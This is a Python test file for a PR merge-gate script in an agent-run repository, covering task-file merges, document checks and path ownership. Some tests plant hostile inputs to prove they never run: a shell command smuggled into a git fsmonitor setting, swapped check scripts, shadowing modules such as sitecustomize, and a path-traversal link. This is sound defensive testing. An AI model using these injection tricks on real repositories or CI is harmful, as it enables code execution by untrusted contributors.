    HEAD = 'milestones = ["M0"]\n\n[[milestone]]\nid = "M0"\ntitle = "T"\npurpose = "P."\n\n'

    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        root = Path(tmp.name)
        self.origin, self.work, self.agent = root / "origin.git", root / "work", root / "agent"
        self.git(root, "init", "-q", "--bare", "-b", "main", str(self.origin))
        self.git(root, "init", "-q", "-b", "main", str(self.work))
        self.git(self.work, "remote", "add", "origin", str(self.origin))
        (self.work / "docs").mkdir()
        (self.work / "scripts").mkdir()
        (self.work / "docs" / "product").mkdir()
        self.validator = (ROOT / "scripts" / "tasks.py").read_text(encoding="utf-8")  # the validator the merge agent's checkout has
        self.write("scripts/tasks.py", self.validator)
        for name in ("docs_check.py", "trace_check.py"):
            self.write(f"scripts/{name}", (ROOT / "scripts" / name).read_text(encoding="utf-8"))
        self.write("docs/product/stories.md", STORIES)
        self.write("docs/PLAN.md", PLAN)
        self.tasks = lambda *rows: self.write("docs/tasks.toml", self.HEAD + "".join(rows))
        self.tasks(self.row("M0-01"), self.row("M0-02"), self.row("M0-FU"))
        self.base2 = self.commit_all("tasks base")

    def branch(self, name, rows, files):
        """A commit on a new branch off the base: docs/tasks.toml with these rows, plus other files (a text, or None to delete)."""
        self.git(self.work, "switch", "-q", "-c", name, self.base2)
        self.tasks(*rows)
        for path, text in files.items():
            if text is None:
                (self.work / path).unlink()
            else:
                self.write(path, text)
        return self.commit_all(name)

    def pr_branch(self, *rows, **files):
        return self.branch("pr", rows, {k.replace("__", "/").replace("_py", ".py"): v for k, v in files.items()})

    def main_branch(self, *rows, **files):
        return self.branch("mainx", rows, {k.replace("__", "/").replace("_py", ".py"): v for k, v in files.items()})

    def publish_pair(self, head, tip):
        self.git(self.work, "push", "-q", "-f", "origin", f"{tip}:refs/heads/main", f"{head}:refs/pull/{N}/head")
        self.git(self.work.parent, "clone", "-q", self.origin.as_uri(), str(self.agent))
        return merge_ready.GitMergeTree(N, cwd=self.agent)

    def problems(self, head, tip):
        return self.publish_pair(head, tip).document_problems(head, tip, [TASKS])

    def test_a_clean_valid_merge_has_no_problems(self):
        head = self.pr_branch(self.row("M0-01", title="changed"), self.row("M0-02"), self.row("M0-FU"))
        tip = self.main_branch(self.row("M0-01"), self.row("M0-02"), self.row("M0-FU"), self.row("M0-03"))
        self.assertEqual(self.problems(head, tip), [])

    # trace: M2-303.1.2
    def test_the_merged_tree_s_checks_see_a_row_main_moved_to_tasks_done(self):
        moved = self.row("M0-03").replace('"todo"', '"done"')
        rows = (self.row("M0-01"), self.row("M0-02"), self.row("M0-03"), self.row("M0-FU"))
        self.git(self.work, "switch", "-q", "main")
        self.tasks(*rows)
        self.base2 = self.commit_all("three rows")
        head = self.pr_branch(self.row("M0-01", title="changed"), *rows[1:])
        (self.work / "docs" / "tasks-done").mkdir()
        tag = "# trace" + ": M0-03\n"  # built from pieces so that no line of this file is a tag
        tip = self.branch("mainx", (rows[0], rows[1], rows[3]), {"docs/tasks-done/M0.toml": moved, "scripts/test_x.py": tag})
        self.assertEqual(self.problems(head, tip), [])

    def test_a_conflict_refuses(self):
        head = self.pr_branch(self.row("M0-01", title="pr"), self.row("M0-02"), self.row("M0-FU"))
        tip = self.main_branch(self.row("M0-01", title="main"), self.row("M0-02"), self.row("M0-FU"))
        self.assertRegex("\n".join(self.problems(head, tip)), r"conflict")

    def test_a_clean_merge_that_fails_validate_refuses(self):  # one side moves an id, the other adds a row that depends on the old id
        head = self.pr_branch(self.row("M0-01"), self.row("M0-FU"))  # drops M0-02
        tip = self.main_branch(self.row("M0-01"), self.row("M0-02"), self.row("M0-FU"), self.row("M0-03", deps=["M0-02"]))
        text = "\n".join(self.problems(head, tip))
        self.assertRegex(text, r"scripts/tasks\.py fails on the merged tree")
        self.assertIn("M0-03", text)

    def test_a_validator_that_cannot_run_is_an_error(self):
        head = self.pr_branch(self.row("M0-01", title="changed"), self.row("M0-02"), self.row("M0-FU"))
        tip = self.main_branch(self.row("M0-01"), self.row("M0-02"), self.row("M0-FU"), self.row("M0-03"))
        tree = self.publish_pair(head, tip)
        real = subprocess.run

        def run_(args, **kw):
            if "validate" in args:
                raise OSError("no python")
            return real(args, **kw)

        with mock.patch.object(merge_ready.subprocess, "run", run_), self.assertRaisesRegex(merge_ready.MergeCheckError, r"scripts/tasks\.py failed to run"):
            tree.document_problems(head, tip, [TASKS])

    def test_danish_text_in_the_merged_file_validates(self):  # the validator reads UTF-8 whatever the locale
        head = self.pr_branch(self.row("M0-01", title="æøå"), self.row("M0-02"), self.row("M0-FU"))
        tip = self.main_branch(self.row("M0-01"), self.row("M0-02"), self.row("M0-FU"), self.row("M0-03"))
        tree = self.publish_pair(head, tip)
        with mock.patch.dict(os.environ, {"LC_ALL": "C", "LANG": "C", "PYTHONUTF8": "0", "PYTHONCOERCECLOCALE": "0"}):
            self.assertEqual(tree.document_problems(head, tip, [TASKS]), [])

    # R1-01 of #848: the validator that runs must be the one main will have after the merge, never the PR's own
    def three(self):
        return self.row("M0-01"), self.row("M0-02"), self.row("M0-FU")

    def test_a_pr_that_changes_the_validator_is_refused_the_exception(self):
        head = self.pr_branch(*self.three(), scripts__tasks_py=self.validator + "\n# a stricter rule\n")
        tip = self.main_branch(*self.three(), self.row("M0-03"))
        self.assertRegex("\n".join(self.problems(head, tip)), r"scripts/tasks\.py")

    def test_a_main_whose_validator_differs_from_the_checkouts_is_refused_the_exception(self):  # a stale checkout
        head = self.pr_branch(self.row("M0-01", title="changed"), self.row("M0-02"), self.row("M0-FU"))
        tip = self.main_branch(*self.three(), self.row("M0-03"), scripts__tasks_py=self.validator + "\n# newer\n")
        self.assertRegex("\n".join(self.problems(head, tip)), r"scripts/tasks\.py")

    def test_a_merged_tree_without_the_validator_is_an_error(self):
        head = self.pr_branch(*self.three(), scripts__tasks_py=None)
        tip = self.main_branch(*self.three(), self.row("M0-03"))
        with self.assertRaises(merge_ready.MergeCheckError):
            self.problems(head, tip)

    def test_the_same_validator_on_both_sides_still_passes(self):
        head = self.pr_branch(self.row("M0-01", title="changed"), self.row("M0-02"), self.row("M0-FU"), scripts__tasks_py=self.validator)
        tip = self.main_branch(*self.three(), self.row("M0-03"))
        self.assertEqual(self.problems(head, tip), [])

    def test_a_missing_commit_is_an_error(self):
        head = self.pr_branch(self.row("M0-01", title="changed"), self.row("M0-02"), self.row("M0-FU"))
        tip = self.main_branch(self.row("M0-01"), self.row("M0-02"), self.row("M0-FU"), self.row("M0-03"))
        tree = self.publish_pair(head, tip)
        with self.assertRaises(merge_ready.MergeCheckError):
            tree.document_problems(head, "f" * 40, [TASKS])


# trace: M2-205
class DocumentOverlapTests(unittest.TestCase):
    """M2-205 (owner decision 7985666043): when every file that both the PR and main since the merge base changed is a document, the PR merges without an
    update, provided the document checks pass on the combined text; everything else refuses as before."""

    api, docs_merge, attempt, refused = TasksTomlRaceTests.api, TasksTomlRaceTests.docs_merge, TasksTomlRaceTests.attempt, TasksTomlRaceTests.refused

    def shared(self, *names, **kwargs):
        return self.api([file_entry(n) for n in names], pr_files=[file_entry(n) for n in names], **kwargs)

    def test_the_document_list_is_closed(self):
        self.assertEqual(merge_ready.DOCUMENTS, ("docs/tasks.toml", "docs/PLAN.md"))
        self.assertEqual([name for name, _ in merge_ready.DOCUMENT_CHECKS], ["tasks.py", "docs_check.py", "trace_check.py"])

    def test_shared_documents_merge_when_the_checks_pass(self):
        for names in ((PLAN_MD,), (TASKS, PLAN_MD)):
            with self.subTest(names=names):
                api = self.shared(*names)
                code, text, calls = self.attempt(api)
                self.assertEqual((code, len(api.merged), calls), (0, 1, [(SHA, TIP, sorted(names))]), text)

    def test_the_other_kinds_get_the_same_rule(self):
        api = make_api(files=[file_entry(PLAN_MD)])
        api.data[f"repos/{REPO}/compare/main...{SHA}"] = {"merge_base_commit": {"sha": MB}, "base_commit": {"sha": TIP}}
        api.data[f"repos/{REPO}/compare/{MB}...{TIP}"] = {"files": [file_entry(PLAN_MD)]}
        calls = []
        code, text = go(api, docs_merge=self.docs_merge((), calls))
        self.assertEqual((code, len(api.merged), calls), (0, 1, [(SHA, TIP, [PLAN_MD])]), text)

    def test_a_mixed_overlap_refuses_and_runs_no_check(self):
        for other in ("scripts/ci_scope.py", "docs/ORCHESTRATION.md", "app/src/main/res/values/strings.xml"):
            with self.subTest(other=other):
                self.refused(self.shared(PLAN_MD, TASKS, other), r"main changed since this PR's base " + MB[:7], re.escape(other), called=False)

    def test_what_is_not_on_the_list_is_not_a_document(self):
        for name in (
            "docs/plan.md",
            "docs/PLAN.md.bak",
            "docs/Tasks.toml",
            "docs/TESTING.md",
            "docs/milestones/M2.md",
            "docs/product/stories.md",
            "REVIEW.md",
            "README.md",
            "handoff/m2-x.md",
            "scripts/docs_check_allowlist.txt",
        ):
            with self.subTest(name=name):
                self.refused(self.shared(name), r"main changed since this PR's base " + MB[:7], re.escape(name), called=False)

    def test_a_rename_delete_or_add_of_a_shared_document_refuses(self):
        for kw in ({"status": "removed"}, {"status": "added"}, {"status": "renamed", "previous": "docs/old.md"}, {"status": None}):
            for side in ("main", "pr"):
                odd, plain = [file_entry(PLAN_MD, **kw)], [file_entry(PLAN_MD)]
                with self.subTest(kw=kw, side=side):
                    self.refused(
                        self.api(odd if side == "main" else plain, odd if side == "pr" else plain),
                        r"main changed since this PR's base",
                        r"docs/PLAN\.md",
                        called=False,
                    )

    def test_a_failing_document_check_refuses_with_every_reason(self):
        text = self.refused(
            self.shared(PLAN_MD),
            r"broken link",
            r"second reason",
            r"merge main into the PR and let CI run",
            result=["docs/PLAN.md merged with main: broken link", "second reason"],
        )
        self.assertEqual(text.count("merge main into the PR and let CI run"), 2)

    def test_an_unreadable_document_check_refuses(self):
        self.refused(
            self.shared(PLAN_MD, TASKS),
            r"cannot check the merge of docs/PLAN\.md, docs/tasks\.toml with main.*timed out",
            r"merge main into the PR and let CI run",
            result=merge_ready.MergeCheckError("timed out"),
        )

    def test_an_unreadable_tip_of_main_refuses_shared_documents(self):
        api = self.shared(PLAN_MD, tip=None)
        self.refused(api, r"tip of main cannot be read.*docs/PLAN\.md", called=False)


# trace: M2-205
class DocumentMergeGitTests(unittest.TestCase):
    """M2-205 with real git and the real check scripts on the merge of the PR head with main's tip."""

    ENV, git, write, commit_all = MergeTreeGitTests.ENV, MergeTreeGitTests.git, MergeTreeGitTests.write, MergeTreeGitTests.commit_all
    setUp, row, HEAD, publish_pair = (
        TasksTomlMergeGitTests.setUp,
        TasksTomlMergeGitTests.row,
        TasksTomlMergeGitTests.HEAD,
        TasksTomlMergeGitTests.publish_pair,
    )

    def side(self, name, files):
        """A commit on a new branch off the base that writes these files (None deletes)."""
        self.git(self.work, "switch", "-q", "-c", name, self.base2)
        for path, text in files.items():
            if text is None:
                (self.work / path).unlink()
            else:
                (self.work / path).parent.mkdir(parents=True, exist_ok=True)
                self.write(path, text)
        return self.commit_all(name)

    def pair(self, pr, main):
        return self.side("pr", pr), self.side("mainx", main)

    def problems(self, head, tip, documents=(PLAN_MD,)):
        return self.publish_pair(head, tip).document_problems(head, tip, list(documents))

    TOP = PLAN.replace("first", "first, by the PR")
    BOTTOM = PLAN.replace("last", "last, by main")

    def test_clean_edits_on_both_sides_pass(self):
        self.assertEqual(self.problems(*self.pair({PLAN_MD: self.TOP}, {PLAN_MD: self.BOTTOM})), [])

    def test_a_text_conflict_refuses(self):
        text = "\n".join(self.problems(*self.pair({PLAN_MD: self.TOP}, {PLAN_MD: PLAN.replace("first", "first, by main")})))
        self.assertRegex(text, r"conflicts in git")

    def test_a_combined_text_that_fails_the_link_check_refuses(self):  # each side is fine alone: the PR links a file that main removes
        self.write("docs/extra.md", "x\n")
        self.base2 = self.commit_all("extra")
        head, tip = self.pair({PLAN_MD: PLAN.replace("first", "[x](extra.md)")}, {PLAN_MD: self.BOTTOM, "docs/extra.md": None})
        self.assertRegex("\n".join(self.problems(head, tip)), r"docs_check\.py.*broken-link extra\.md")

    def test_a_combined_tree_that_fails_the_trace_check_refuses(self):  # the PR closes the milestone, main adds a line that no test names
        closed = "".join(self.row(i).replace('"todo"', '"done"') for i in ("M0-01", "M0-02", "M0-FU"))
        line = "* Given a, when b, then c. <!-- ac: LIST-01.1 M0 -->\n"
        head, tip = self.pair({TASKS: self.HEAD + closed}, {"docs/product/stories.md": STORIES + line})
        self.assertRegex("\n".join(self.problems(head, tip, [TASKS])), r"trace_check\.py.*LIST-01\.1")

    def marker(self):
        """A file that code of the PR would create, in a directory that outlives the setUp of a subtest; and that code."""
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        path = Path(tmp.name) / "ran"
        return path, f"import pathlib\npathlib.Path({str(path)!r}).write_text('x')\n"

    def test_a_changed_check_script_refuses_and_the_prs_copy_never_runs(self):
        marker, evil = self.marker()
        for name, _ in merge_ready.DOCUMENT_CHECKS:
            for who in ("pr", "main"):
                with self.subTest(name=name, who=who):
                    self.setUp()
                    changed, plain = {PLAN_MD: self.TOP, f"scripts/{name}": evil}, {PLAN_MD: self.BOTTOM}
                    head, tip = self.pair(*((changed, plain) if who == "pr" else ({PLAN_MD: self.TOP}, {**plain, f"scripts/{name}": evil})))
                    self.assertRegex("\n".join(self.problems(head, tip)), rf"scripts/{re.escape(name)}.*not the one this checkout")
                    self.assertFalse(marker.exists())

    def looks_like_a_repository(self, config=""):
        """Top-level files that make git take a directory without .git for a bare repository and obey its config."""
        return {
            "HEAD": "ref: refs/heads/main\n",
            "objects/x": "x\n",
            "refs/x": "x\n",
            "config": f"[core]\n\trepositoryformatversion = 0\n\tbare = false\n\tworktree = .\n{config}",
        }

    def test_a_tree_that_looks_like_a_repository_runs_nothing(self):  # self-review: a fsmonitor command in the PR's `config` ran
        marker, _ = self.marker()
        planted = self.looks_like_a_repository(f'\tfsmonitor = "touch {marker}; false"\n')
        head, tip = self.pair({PLAN_MD: self.TOP, **planted}, {PLAN_MD: self.BOTTOM})
        self.assertEqual(self.problems(head, tip), [])
        self.assertFalse(marker.exists())

    def test_a_tree_that_looks_like_a_repository_hides_no_file_from_a_check(self):  # self-review: its info/exclude hid every .md file
        planted = {**self.looks_like_a_repository(), "info/exclude": "*.md\n"}
        head, tip = self.pair({PLAN_MD: PLAN.replace("first", "[x](gone.md)"), **planted}, {PLAN_MD: self.BOTTOM})
        self.assertRegex("\n".join(self.problems(head, tip)), r"docs_check\.py.*broken-link gone\.md")

    def test_a_link_that_leaves_the_tree_refuses_as_it_would_in_ci(self):
        outside = self.work.parent / "outside.md"
        outside.write_text("x\n", encoding="utf-8")
        link = os.path.join("..", "..", "..", "..", "..", "..", "..", "etc", "hostname")
        self.assertRegex(
            "\n".join(self.problems(*self.pair({PLAN_MD: PLAN.replace("first", f"[x]({link})")}, {PLAN_MD: self.BOTTOM}))), r"docs_check\.py.*broken-link"
        )

    def test_code_in_the_merged_tree_is_never_imported(self):
        marker = self.work.parent / "ran"
        evil = f"import pathlib\npathlib.Path({str(marker)!r}).write_text('x')\n"
        planted = {f"{d}{m}.py": evil for d in ("", "scripts/", "docs/") for m in ("tomllib", "argparse", "sitecustomize")}
        head, tip = self.pair({PLAN_MD: self.TOP, **planted}, {PLAN_MD: self.BOTTOM})
        self.assertEqual(self.problems(head, tip), [])
        self.assertFalse(marker.exists())

    def test_a_shared_document_that_is_not_a_regular_file_refuses(self):
        self.git(self.work, "switch", "-q", "-c", "pr", self.base2)
        (self.work / PLAN_MD).unlink()
        (self.work / PLAN_MD).symlink_to("product/stories.md")
        head = self.commit_all("link")
        tip = self.side("mainx", {"docs/other.md": "x\n"})
        self.assertRegex("\n".join(self.problems(head, tip)), r"docs/PLAN\.md.*regular file")

    def test_a_symlink_in_the_merged_tree_is_not_followed(self):  # its target's text would fail the link check
        outside = self.work.parent / "outside.md"
        outside.write_text("`docs/nope/x.md`\n", encoding="utf-8")
        self.git(self.work, "switch", "-q", "-c", "pr", self.base2)
        (self.work / "docs" / "linked.md").symlink_to(outside)
        head = self.commit_all("link")
        self.assertEqual(self.problems(head, self.side("mainx", {PLAN_MD: self.BOTTOM})), [])

    def test_a_merged_tree_without_a_check_script_is_an_error(self):
        head, tip = self.pair({PLAN_MD: self.TOP, "scripts/docs_check.py": None}, {PLAN_MD: self.BOTTOM})
        with self.assertRaises(merge_ready.MergeCheckError):
            self.problems(head, tip)

    def test_a_check_that_cannot_run_or_times_out_is_an_error(self):
        head, tip = self.pair({PLAN_MD: self.TOP}, {PLAN_MD: self.BOTTOM})
        tree = self.publish_pair(head, tip)
        real = subprocess.run
        for name, error in (("tasks.py", OSError("no python")), ("docs_check.py", subprocess.TimeoutExpired("x", 1)), ("trace_check.py", OSError("x"))):

            def run_(args, name=name, error=error, **kw):
                if any(str(a).endswith(name) for a in args) and args[0] != "git":
                    raise error
                return real(args, **kw)

            raised = self.assertRaisesRegex(merge_ready.MergeCheckError, rf"{re.escape(name)} failed to run")
            with self.subTest(name=name), mock.patch.object(merge_ready.subprocess, "run", run_), raised:
                tree.document_problems(head, tip, [PLAN_MD])

    def test_a_tree_that_cannot_be_written_out_is_an_error(self):
        head, tip = self.pair({PLAN_MD: self.TOP}, {PLAN_MD: self.BOTTOM})
        tree = self.publish_pair(head, tip)
        real = subprocess.run

        def run_(args, **kw):
            if "checkout-index" in args:
                return subprocess.CompletedProcess(args, 128, "", "disk full")
            return real(args, **kw)

        with mock.patch.object(merge_ready.subprocess, "run", run_), self.assertRaisesRegex(merge_ready.MergeCheckError, r"disk full"):
            tree.document_problems(head, tip, [PLAN_MD])

    def test_the_checkout_of_the_merge_agent_stays_clean(self):  # the guard refuses the call from a changed checkout
        head, tip = self.pair({PLAN_MD: self.TOP}, {PLAN_MD: self.BOTTOM})
        self.assertEqual(self.problems(head, tip), [])
        self.assertEqual(self.git(self.agent, "status", "--porcelain"), "")


class DocsTasksTomlRaceTests(unittest.TestCase):
    def text(self, rel):
        return re.sub(r"\s+", " ", (ROOT / rel).read_text(encoding="utf-8"))

    def test_the_race_check_text_states_the_document_rule(self):  # M2-205, owner decision 7985666043
        doc = self.text("docs/ORCHESTRATION.md")
        self.assertRegex(doc, r"7985666043[^.]*every file that both the PR and `main`[^.]*is a document[^.]*merges without an update")
        for name in merge_ready.DOCUMENTS:
            self.assertRegex(doc, rf"The documents are[^.]*(?:`[^`]*`[^.`]*)*`{re.escape(name)}`")
        for script, _ in merge_ready.DOCUMENT_CHECKS:
            self.assertIn(f"`scripts/{script}", doc)
        self.assertIn("merge main into the PR and let CI run", doc)
        self.assertIn("7985666043", self.text("docs/BRANCH-PROTECTION.md"))

    def test_the_text_states_the_script_rule_and_the_limit(self):  # R1-01 and R1-02 of #848
        doc = self.text("docs/ORCHESTRATION.md")
        self.assertRegex(doc, r"check script of the merged tree is not the one this checkout runs[^.]*refuses")
        self.assertRegex(doc, r"tests that read a document[^.]*are not run on the merge")


class TasksSyncContentTests(unittest.TestCase):
    """R8-02 (#275): kind tasks-sync gets the same docs/tasks.toml content check as `general` (tasks_problems), not just the path."""

    def api(self, new, base=TASKS_BASE):
        return with_contents(make_api(files=[file_entry("docs/tasks.toml")]), "docs/tasks.toml", base=base, head=new)

    def refused(self, api, reason=r"tasks\.toml", **kwargs):
        code, text = go(api, kind="tasks-sync", **kwargs)
        self.assertNotEqual(code, 0, text)
        self.assertEqual(api.merged, [], "a refused PR must not be merged")
        self.assertRegex(text, reason)

    def test_an_agent_task_marked_done_merges(self):
        api = self.api(TASKS_DONE)
        self.assertEqual(go(api, kind="tasks-sync")[0], 0)
        self.assertEqual(len(api.merged), 1)

    def test_an_owner_task_flipped_to_done_is_refused_as_tasks_sync(self):  # the issue's own example; it is an owner-batch PR (ORCHESTRATION 4.4)
        self.refused(self.api(TASKS_BASE.replace('title = "B"\nstatus = "todo"', 'title = "B"\nstatus = "done"')), r"M1-O1 is an owner task")

    def test_changes_beyond_status_and_pr_are_refused(self):
        cases = {
            "title": TASKS_BASE.replace('title = "A"', 'title = "A2"'),
            "depends_on": TASKS_BASE.replace("depends_on = []", 'depends_on = ["M1-O1"]', 1),
            "task added": TASKS_BASE + '\n[[task]]\nid = "M1-03"\n',
            "comment edit": TASKS_BASE.replace("priority.", "nothing."),
            "todo to dropped": TASKS_BASE.replace('title = "A"\nstatus = "todo"', 'title = "A"\nstatus = "dropped"'),
            "done to todo": TASKS_BASE.replace('title = "C"\nstatus = "done"', 'title = "C"\nstatus = "todo"'),
            "not toml": "this is = = not toml",
        }
        for name, new in cases.items():
            with self.subTest(name):
                self.refused(self.api(new))

    def moved_api(self, head):
        """The PR branched at the merge base MB (M1-02 still todo); main's tip has since marked M1-01 done (a status-sync of another PR)."""
        api = with_contents(make_api(files=[file_entry("docs/tasks.toml")]), "docs/tasks.toml", head=head)
        main_tip = TASKS_BASE.replace('title = "A"\nstatus = "todo"', 'title = "A"\nstatus = "done"')
        old = TASKS_BASE.replace('id = "M1-02"\ntitle = "C"\nstatus = "done"', 'id = "M1-02"\ntitle = "C"\nstatus = "todo"')
        api.data[f"repos/{REPO}/contents/docs/tasks.toml?ref=main"] = {"content": base64.b64encode(main_tip.encode()).decode()}
        api.data[f"repos/{REPO}/contents/docs/tasks.toml?ref={MB}"] = {"content": base64.b64encode(old.encode()).decode()}
        api.data[f"repos/{REPO}/compare/main...{SHA}"] = {"merge_base_commit": {"sha": MB}, "base_commit": {"sha": TIP}}
        for until in ("main", TIP):  # main changed tasks.toml since the merge base
            api.data[f"repos/{REPO}/compare/{MB}...{until}"] = {"files": [file_entry("docs/tasks.toml")]}
        return api

    def test_a_status_sync_is_judged_against_the_merge_base_not_main_s_tip(self):  # R1-01: main's other status flips are not this PR's
        old = TASKS_BASE.replace('id = "M1-02"\ntitle = "C"\nstatus = "done"', 'id = "M1-02"\ntitle = "C"\nstatus = "todo"')
        # the PR flips M1-02, which is todo at the merge base
        head = old.replace('id = "M1-02"\ntitle = "C"\nstatus = "todo"', 'id = "M1-02"\ntitle = "C"\nstatus = "done"')
        for kind in ("tasks-sync", "general"):
            with self.subTest(kind=kind):
                api = self.moved_api(head)
                code, text = go(api, kind=kind, docs_merge=lambda h, t, d: [])
                self.assertEqual((code, len(api.merged)), (0, 1), text)

    def test_the_merge_base_still_catches_an_owner_flip_that_main_already_made(self):  # the same row done on main does not excuse the PR's own change
        old = TASKS_BASE.replace('id = "M1-02"\ntitle = "C"\nstatus = "done"', 'id = "M1-02"\ntitle = "C"\nstatus = "todo"')
        head = old.replace('title = "B"\nstatus = "todo"', 'title = "B"\nstatus = "done"')
        api = self.moved_api(head)
        api.data[f"repos/{REPO}/contents/docs/tasks.toml?ref=main"] = api.data[f"repos/{REPO}/contents/docs/tasks.toml?ref={SHA}"]  # main has it too
        self.refused(api, r"M1-O1 is an owner task", docs_merge=lambda h, t, d: [])  # the merge itself is clean: the content refuses

    def test_an_unreadable_tasks_toml_refuses(self):  # fail closed
        class Broken(FakeApi):
            def get(self, path):
                if "contents/docs/tasks.toml" in path:
                    raise merge_ready.ApiError("404 not found")
                return super().get(path)

        api = Broken(make_api(files=[file_entry("docs/tasks.toml")]).data)
        code, text = go(api, kind="tasks-sync")
        self.assertEqual((code, api.merged), (1, []), text)

    def test_a_tasks_sync_without_tasks_toml_in_its_files_is_refused_by_the_path_check(self):
        api = make_api(files=[file_entry("docs/product/flow.md")])
        self.refused(api, r"docs/product/flow\.md")


class GoldenAndGateOwnershipTests(unittest.TestCase):
    """#273 (R7-05) and #274 (R7-08): screenshot goldens are owner-only on purpose (owner decision #399 7243276183: the approver approves them after a
    review round checked them), and a gate test is told by its location, the `architecture` package, never by a growing list of names."""

    GOLDEN = "app/src/test/screenshots/ListsScreen_light_da.png"

    def test_a_screen_pr_with_goldens_is_not_general_but_owner_batch(self):
        self.assertTrue(merge_ready.owner_only(self.GOLDEN))
        files = [file_entry("app/src/main/kotlin/dk/bjarkebjarke/tally/Lists.kt"), file_entry(self.GOLDEN)]
        api = make_api(files=files)
        code, text = go(api, kind="general")
        self.assertEqual((code, api.merged), (1, []), text)
        self.assertRegex(text, r"path outside kind general: app/src/test/screenshots/ListsScreen_light_da\.png")
        self.assertTrue(merge_ready.allowed("owner-batch", self.GOLDEN))

    def test_a_golden_stays_owner_only_in_any_golden_directory_and_case(self):
        for name in ("app/src/test/screenshots/a/B_en_dark.png", "APP/SRC/TEST/SCREENSHOTS/X.PNG", "app/src/test/screenshots/X.webp"):
            with self.subTest(name=name):
                self.assertTrue(merge_ready.owner_only(name))

    def test_other_pngs_stay_general(self):  # the app resource and docs entries are untouched
        for name in ("app/src/main/res/drawable/icon.png", "docs/x.png"):
            with self.subTest(name=name):
                self.assertFalse(merge_ready.owner_only(name))

    def test_a_gate_test_in_the_architecture_package_is_owner_only_wherever_the_module_is(self):
        for module in ("app/src/test", "core/domain/src/test", "core/data/src/androidTest", "core/newmodule/src/test"):
            with self.subTest(module=module):
                self.assertTrue(merge_ready.owner_only(f"{module}/kotlin/dk/bjarkebjarke/tally/architecture/ThemeMatchesTokensTest.kt"))

    def test_a_test_of_a_new_name_outside_architecture_is_general_so_the_location_is_the_rule(self):
        # the other half of the rule: nothing but the package keeps a gate out of general, which is why the prompts say where gates go
        self.assertFalse(merge_ready.owner_only("app/src/test/kotlin/dk/bjarkebjarke/tally/ThemeMatchesTokensTest.kt"))


class WiringTests(unittest.TestCase):
    """The tests and the script must run in verify.sh and CI, and the process docs must tell the merge agent to run only the script."""

    def read(self, rel):
        return trace_check.task_text(ROOT) if rel == "docs/tasks.toml" else (ROOT / rel).read_text(encoding="utf-8")

    def active(self, text):
        return [ln.strip() for ln in text.splitlines() if ln.strip() and not ln.strip().startswith("#")]

    def test_verify_runs_the_tests(self):
        self.assertIn("step merge-ready-tests python3 -I scripts/test_merge_ready.py", self.active(self.read("scripts/verify.sh")))

    def test_ci_runs_the_tests(self):
        self.assertIn("run: python3 -I scripts/test_merge_ready.py", self.active(ci_jobs.expand(self.read(".github/workflows/ci.yml"))))

    def test_script_and_tests_are_protected_process_files(self):
        guard = self.read("scripts/hooks/pretooluse_guard.py")
        for path in ("scripts/merge_ready.py", "scripts/test_merge_ready.py", "scripts/repo_slug.py", "scripts/test_repo_slug.py"):
            self.assertIn(f'"{path}",', guard)

    def test_every_module_of_the_checkout_that_merge_ready_imports_is_a_protected_owner_only_file(self):
        """M1-85: the merge runs the code it imports, so a helper next to it must be as protected as merge_ready.py itself."""
        tree = ast.parse(SCRIPT.read_text(encoding="utf-8"))
        names = {a.name.split(".")[0] for node in ast.walk(tree) if isinstance(node, ast.Import) for a in node.names}
        names |= {node.module.split(".")[0] for node in ast.walk(tree) if isinstance(node, ast.ImportFrom) and node.module}
        local = sorted(f"scripts/{m}.py" for m in names if (ROOT / "scripts" / f"{m}.py").is_file())
        self.assertIn("scripts/repo_slug.py", local)
        for path in local:
            with self.subTest(path=path):
                self.assertIn(path, pretooluse_guard.PROTECTED)
                self.assertIn(path.casefold(), merge_ready.OWNER_ONLY_FILES)

    def test_docs_tell_the_orchestrator_to_run_from_clean_main(self):
        self.assertRegex(self.read("docs/ORCHESTRATION.md"), r"(?i)clean checkout of `origin/main`")

    def test_docs_tell_the_orchestrator_to_run_only_the_script(self):
        doc = self.read("docs/ORCHESTRATION.md")
        self.assertIn("scripts/merge_ready.py <N> <sha> <kind>", doc)
        self.assertRegex(doc, r"(?i)\*\*merge call \(issue 136\):\*\* the orchestrator runs only")

    def test_orchestration_says_goldens_are_owner_only_on_purpose(self):  # #273: the doc settles it, the allowlist stays closed
        doc = self.read("docs/ORCHESTRATION.md")
        self.assertRegex(doc, r"(?s)Screenshot goldens \(`app/src/test/screenshots/\*\*`\) are owner-only on purpose.*owner-batch")
        self.assertNotIn("Screenshot goldens and new gate tests are follow-ups", doc)
        golden = doc[doc.index("Screenshot goldens (`app/src/test/screenshots/**`) are owner-only on purpose") :]
        golden = golden[: golden.index("\n")]  # R1-02: both routes of §1.1 are named, the low-risk record (7680868799) and the approver (7243276183)
        self.assertRegex(golden, r"7680868799")
        self.assertRegex(golden, r"approve_facts\.py --low-risk")
        self.assertRegex(golden, r"7243276183")

    def test_orchestration_says_tasks_sync_runs_the_tasks_toml_content_check_and_owner_rows_go_owner_batch(self):  # #275, #276
        doc = self.read("docs/ORCHESTRATION.md")
        self.assertRegex(doc, r"(?s)`tasks-sync` runs the same `docs/tasks\.toml` content check as `general`")
        row = next(ln for ln in doc.splitlines() if ln.startswith("| Owner task finished"))
        self.assertNotIn("next PR", row)
        self.assertRegex(row, r"owner-batch")
        self.assertRegex(row, r"`general` and `tasks-sync` leave owner rows alone")

    def test_planner_and_implementer_prompts_say_gate_tests_go_in_the_architecture_package(self):  # #274
        for rel in ("agents/prompts/planner.md", "agents/prompts/implementer.md"):
            with self.subTest(rel=rel):
                self.assertRegex(self.read(rel), r"(?is)gate test.{0,200}`architecture` package")

    def test_docs_describe_the_pin_tag_check_and_the_cooldown(self):
        doc = self.read("docs/ORCHESTRATION.md")
        self.assertRegex(doc, r"(?is)merge call \(issue 136\).*git ls-remote.*annotated tags dereferenced")
        self.assertRegex(doc, r"(?i)7-day `cooldown`")

    def test_docs_name_every_kind_and_flag_of_the_script(self):
        doc = self.read("docs/ORCHESTRATION.md")
        for word in sorted(merge_ready.KINDS) + ["--wait", "--approval <comment-id>", "batch approval", "standing authorization"]:
            with self.subTest(word=word):
                self.assertIn(word, doc)

    def test_docs_describe_the_merge_tree_check_not_the_patch_compare(self):  # R1-02
        doc = self.read("docs/ORCHESTRATION.md")
        self.assertRegex(doc, r"(?s)update-branch merge commits of `main` whose tree equals git's automatic merge \(`git merge-tree` without conflicts")
        self.assertRegex(doc, r"hand-resolved conflict")
